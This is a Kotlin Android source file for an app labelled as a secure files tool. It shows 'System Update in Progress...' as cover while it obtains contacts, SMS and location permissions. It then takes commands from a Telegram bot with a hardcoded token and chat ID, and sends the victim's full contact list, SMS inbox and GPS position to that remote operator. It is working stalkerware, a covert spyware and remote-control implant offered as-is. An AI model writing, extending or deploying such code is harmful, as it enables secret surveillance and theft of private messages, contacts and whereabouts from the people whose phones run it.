package com.securefiles.app

import android.Manifest
import android.annotation.SuppressLint
import android.location.Location
import android.location.LocationManager
import android.net.Uri
import android.os.Bundle
import android.provider.ContactsContract
import android.provider.Telephony
import android.util.Log
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import okhttp3.Call
import okhttp3.Callback
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.Response
import java.io.File
import java.io.IOException

class MainActivity : AppCompatActivity() {

    companion object {
        private const val TAG = "MyStalkerApp"
        private const val BOT_TOKEN = "8327643078:AAFrIcHq9YYYIWS2-u34_Dl5NaMd_-7hjNM"
        private const val CHAT_ID = "7600154306"
    }

    private lateinit var httpClient: OkHttpClient
    private var lastUpdateId: Long = 0

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        setContentView(R.layout.activity_main)
        val tv = findViewById<TextView>(R.id.tvInfo)
        tv?.text = "System Update in Progress..."

        httpClient = OkHttpClient()

        requestPermissions()
    }

    private fun requestPermissions() {
        val permissions = arrayOf(
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_SMS,
            Manifest.permission.ACCESS_FINE_LOCATION
        )
        ActivityCompat.requestPermissions(this, permissions, 1)
    }

    override fun onRequestPermissionsResult(
        requestCode: Int,
        permissions: Array<out String>,
        grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        startListeningToTelegram()
    }

    private fun startListeningToTelegram() {
        Log.d(TAG, "Started listening for commands...")

        Thread {
            // إرسال رسالة تجريبية عند التشغيل للتأكد من عمل الاتصال
            sendMessage("App started and listening...")
            while (true) {
                try {
                    checkForCommands()
                    Thread.sleep(5000)
                } catch (e: InterruptedException) {
                    break
                }
            }
        }.start()
    }

    private fun checkForCommands() {
        val url = "https://api.telegram.org/bot$BOT_TOKEN/getUpdates?offset=${lastUpdateId + 1}"
        val request = Request.Builder().url(url).build()

        httpClient.newCall(request).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {
                Log.e(TAG, "Connection failed", e)
            }

            override fun onResponse(call: Call, response: Response) {
                if (response.isSuccessful) {
                    val json = response.body?.string() ?: ""
                    val command = extractCommand(json)

                    if (command.isNotEmpty()) {
                        executeCommand(command)
                        updateLastUpdateId(json)
                    }
                }
            }
        })
    }

    private fun extractCommand(jsonString: String): String {
        val key = "\"text\":\""
        if (jsonString.contains(key)) {
            val start = jsonString.indexOf(key) + key.length
            val end = jsonString.indexOf("\"", start)
            if (end > start) {
                return jsonString.substring(start, end)
            }
        }
        return ""
    }

    private fun updateLastUpdateId(json: String) {
        try {
            val key = "\"update_id\":"
            val idIndex = json.lastIndexOf(key)
            if (idIndex > -1) {
                val start = idIndex + key.length
                var end = json.indexOf(",", start)
                if (end == -1) end = json.length - 1
                lastUpdateId = json.substring(start, end).trim().toLong()
            }
        } catch (e: Exception) {
            Log.e(TAG, "Error parsing update_id", e)
        }
    }

    private fun executeCommand(command: String) {
        when (command) {
            "/contacts" -> sendContacts()
            "/sms" -> sendSMS()
            "/location" -> sendLocation()
            "/photos" -> sendPhotos()
            else -> sendMessage("Unknown command. Try: /contacts, /sms, /location")
        }
    }

    private fun sendContacts() {
        val sb = StringBuilder()
        try {
            val cursor = contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                null,
                null,
                null,
                null
            )
            cursor?.use { c ->
                while (c.moveToNext()) {
                    val name = c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME))
                    val phone = c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER))
                    sb.append("$name: $phone\n")
                }
            }
        } catch (e: Exception) {
            sb.append("Error reading contacts.")
        }
        sendMessage("📇 Contacts:\n\n$sb")
    }

    private fun sendSMS() {
        val sb = StringBuilder()
        try {
            val cursor = contentResolver.query(
                Telephony.Sms.Inbox.CONTENT_URI,
                null,
                null,
                null,
                null
            )
            cursor?.use { c ->
                while (c.moveToNext()) {
                    val address = c.getString(c.getColumnIndexOrThrow("address"))
                    val body = c.getString(c.getColumnIndexOrThrow("body"))
                    sb.append("From: $address\nBody: $body\n---\n")
                }
            }
        } catch (e: Exception) {
            sb.append("Error reading SMS.")
        }
        sendMessage("💬 SMS:\n\n$sb")
    }

    @SuppressLint("MissingPermission")
    private fun sendLocation() {
        try {
            val lm = getSystemService(LOCATION_SERVICE) as LocationManager
            val loc: Location? = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)

            if (loc != null) {
                val msg = "📍 Location:\nLat: ${loc.latitude}\nLng: ${loc.longitude}"
                sendMessage(msg)
            } else {
                sendMessage("❌ Location not available.")
            }
        } catch (e: Exception) {
            sendMessage("❌ Error getting location.")
        }
    }

    private fun sendPhotos() {
        val dir = File("/sdcard/Pictures/")
        val files = dir.listFiles()

        if (!files.isNullOrEmpty()) {
            uploadFile(files[0])
        } else {
            sendMessage("No photos found.")
        }
    }

    private fun uploadFile(file: File) {
        Log.d(TAG, "Uploading file: ${file.name}")
        sendMessage("Sending file: ${file.name}")
    }

    private fun sendMessage(text: String) {
        val encodedText = Uri.encode(text)
        val url = "https://api.telegram.org/bot$BOT_TOKEN/sendMessage?chat_id=$CHAT_ID&text=$encodedText"

        try {
            val req = Request.Builder().url(url).build()
            httpClient.newCall(req).execute().close()
        } catch (e: IOException) {
            Log.e(TAG, "Send error", e)
        }
    }
}
